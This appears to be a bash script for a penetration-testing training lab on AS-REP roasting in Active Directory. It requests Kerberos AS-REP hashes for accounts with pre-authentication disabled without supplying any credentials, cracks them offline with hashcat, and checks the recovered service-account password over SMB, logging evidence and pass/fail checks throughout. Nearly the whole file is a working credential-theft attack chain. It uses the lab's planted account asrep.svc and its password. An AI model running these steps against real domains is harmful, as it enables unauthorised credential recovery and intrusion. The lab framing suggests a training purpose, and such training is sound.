#!/usr/bin/env bash
# Lab 03 - AS-REP roasting: request AS-REPs for pre-auth-disabled accounts and
# crack them offline.
#
# Playbook: section 5 (credential access).
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
# shellcheck source=../_lib.sh
source "$(dirname "$HERE")/_lib.sh"

LAB_ID="03"
LAB_SLUG="asrep-roasting"
LAB_TITLE="AS-REP roasting and offline cracking"
LAB_SECTIONS="5"
evidence_init "$HERE/evidence"
require_lab

HASHES="$EVIDENCE/01-asrep-hashes.txt"
USERS="$ROOT/wordlists/users.txt"

{
  banner "3.1 Request AS-REP for accounts without Kerberos pre-authentication"
  echo "[*] unauthenticated request: no credentials are supplied"
  imp GetNPUsers "$REALM/" -usersfile "$USERS" -no-pass \
    -dc-ip "$DC_IP" -format hashcat -outputfile "$HASHES" 2>&1 || true
  echo
  echo "[*] hashes captured: $(grep -c '^\$krb5asrep\$' "$HASHES" 2>/dev/null || echo 0)"
} 2>&1 | tee "$EVIDENCE/01-request.txt"

if grep -q '^\$krb5asrep\$' "$HASHES" 2>/dev/null; then
  check_pass "AS-REP returned without authentication" "$(grep -c '^\$krb5asrep\$' "$HASHES") hash(es)"
else
  check_fail "AS-REP returned without authentication" "no AS-REP hash written"
fi
if grep -qi 'asrep\.svc' "$HASHES" 2>/dev/null; then
  check_pass "Pre-auth-disabled account roasted" "asrep.svc appears in the hash file"
else
  check_fail "Pre-auth-disabled account roasted" "asrep.svc missing from the hash file"
fi

# Pick the hashcat mode from the AS-REP etype (23=RC4, 17=AES128, 18=AES256).
MODE=""
FIRST="$(grep -m1 '^\$krb5asrep\$' "$HASHES" 2>/dev/null || true)"
case "$FIRST" in
  \$krb5asrep\$23\$*) MODE=18200 ;;
  \$krb5asrep\$17\$*) MODE=19800 ;;
  \$krb5asrep\$18\$*) MODE=19900 ;;
esac

{
  banner "3.2 Offline cracking"
  echo "[*] hashcat mode: ${MODE:-unknown} (etype parsed from the AS-REP prefix)"
  if [ -n "$MODE" ] && have hashcat; then
    echo "[*] hashcat -m $MODE against $(wc -l < "$ROOT/wordlists/lab-passwords.txt") candidate passwords"
    hashcat -m "$MODE" "$HASHES" "$ROOT/wordlists/lab-passwords.txt" \
      --force --quiet --potfile-disable --runtime 180 \
      -o "$EVIDENCE/02-cracked.txt" 2>&1 | tail -n 25 || true
    echo
    echo "[*] cracked:"
    cat "$EVIDENCE/02-cracked.txt" 2>/dev/null || echo "(none)"
  else
    echo "[!] hashcat not available or unknown etype - hash retained as offline material"
    echo "[*] manual command: hashcat -m 18200 $HASHES $ROOT/wordlists/lab-passwords.txt"
  fi
} 2>&1 | tee "$EVIDENCE/02-cracking.txt"

if grep -q 'Asrep!Pass2026' "$EVIDENCE/02-cracked.txt" 2>/dev/null; then
  check_pass "AS-REP cracked offline" "asrep.svc:Asrep!Pass2026 recovered from the hash"
fi

{
  banner "3.3 Validating the recovered credential"
  "$PYTHON" "$ROOT/tools/smb_credcheck.py" \
    --host "$DC_IP" --domain "$DOMAIN" --user asrep.svc --password 'Asrep!Pass2026' || true
} 2>&1 | tee "$EVIDENCE/03-credential-validation.txt"

if grep -q -- "-> valid" "$EVIDENCE/03-credential-validation.txt" 2>/dev/null; then
  check_pass "Roasted account authenticates" "asrep.svc:Asrep!Pass2026 accepted"
fi

finish_lab "Recovered an AS-REP without credentials and cracked the service account password offline."
